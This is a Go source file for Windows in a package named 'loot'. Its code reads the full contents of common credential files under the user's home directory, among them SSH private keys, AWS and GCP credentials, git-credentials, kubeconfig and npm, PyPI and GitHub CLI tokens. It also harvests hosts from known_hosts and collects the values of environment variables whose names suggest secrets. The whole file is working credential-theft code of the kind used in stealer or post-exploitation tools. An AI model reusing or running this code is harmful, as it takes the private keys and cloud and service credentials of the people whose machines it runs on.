//go:build windows

package loot

import (
	"bufio"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

var credFilePaths = []struct {
	RelPath string
	Note    string
}{
	{`.ssh\id_rsa`, "SSH private key"},
	{`.ssh\id_ed25519`, "SSH private key (ed25519)"},
	{`.ssh\id_ecdsa`, "SSH private key (ecdsa)"},
	{`.ssh\id_dsa`, "SSH private key (dsa)"},
	{`.aws\credentials`, "AWS credentials"},
	{`.git-credentials`, "Git credentials (plaintext)"},
	{`AppData\Roaming\composer\auth.json`, "Composer auth tokens"},
	{`.config\gh\hosts.yml`, "GitHub CLI auth token"},
	{`.kube\config`, "Kubernetes kubeconfig"},
	{`.npmrc`, "npm config (may contain auth tokens)"},
	{`.pypirc`, "PyPI credentials"},
	{`AppData\Roaming\gcloud\application_default_credentials.json`, "GCP credentials"},
}

// LootFiles scans common credential file locations under the user's home directory.
func LootFiles() ([]Credential, error) {
	home, err := os.UserHomeDir()
	if err != nil {
		return nil, fmt.Errorf("UserHomeDir: %w", err)
	}

	var creds []Credential
	for _, cf := range credFilePaths {
		path := filepath.Join(home, cf.RelPath)
		data, err := os.ReadFile(path)
		if err != nil {
			continue
		}
		creds = append(creds, Credential{
			Source: "file",
			URL:    path,
			Note:   cf.Note + "\n" + string(data),
		})
	}

	knownHosts := filepath.Join(home, `.ssh\known_hosts`)
	if data, err := os.ReadFile(knownHosts); err == nil {
		hosts := extractKnownHosts(data)
		if len(hosts) > 0 {
			creds = append(creds, Credential{
				Source: "ssh_known_hosts",
				Note:   strings.Join(hosts, "\n"),
			})
		}
	}
	return creds, nil
}

func extractKnownHosts(data []byte) []string {
	seen := make(map[string]bool)
	var hosts []string
	scanner := bufio.NewScanner(strings.NewReader(string(data)))
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) < 1 {
			continue
		}
		host := fields[0]
		if strings.HasPrefix(host, "[") {
			if idx := strings.Index(host, "]:"); idx != -1 {
				host = host[1:idx]
			}
		}
		if strings.HasPrefix(host, "|") {
			continue
		}
		for _, h := range strings.Split(host, ",") {
			if !seen[h] {
				seen[h] = true
				hosts = append(hosts, h)
			}
		}
	}
	return hosts
}

// LootEnvVars scans environment variables for credential-like names.
func LootEnvVars() []Credential {
	sensitiveKeys := []string{
		"PASSWORD", "PASSWD", "SECRET", "TOKEN", "API_KEY", "APIKEY",
		"ACCESS_KEY", "AUTH", "CREDENTIAL", "PRIVATE_KEY", "AWS_",
		"AZURE_", "GCP_", "DATABASE_URL", "PGPASSWORD", "MYSQL_PWD",
	}
	var creds []Credential
	for _, env := range os.Environ() {
		parts := strings.SplitN(env, "=", 2)
		if len(parts) != 2 || parts[1] == "" {
			continue
		}
		key, val := parts[0], parts[1]
		upperKey := strings.ToUpper(key)
		for _, s := range sensitiveKeys {
			if strings.Contains(upperKey, s) {
				creds = append(creds, Credential{
					Source:   "env",
					URL:      key,
					Password: val,
					Note:     fmt.Sprintf("environment variable %s", key),
				})
				break
			}
		}
	}
	return creds
}
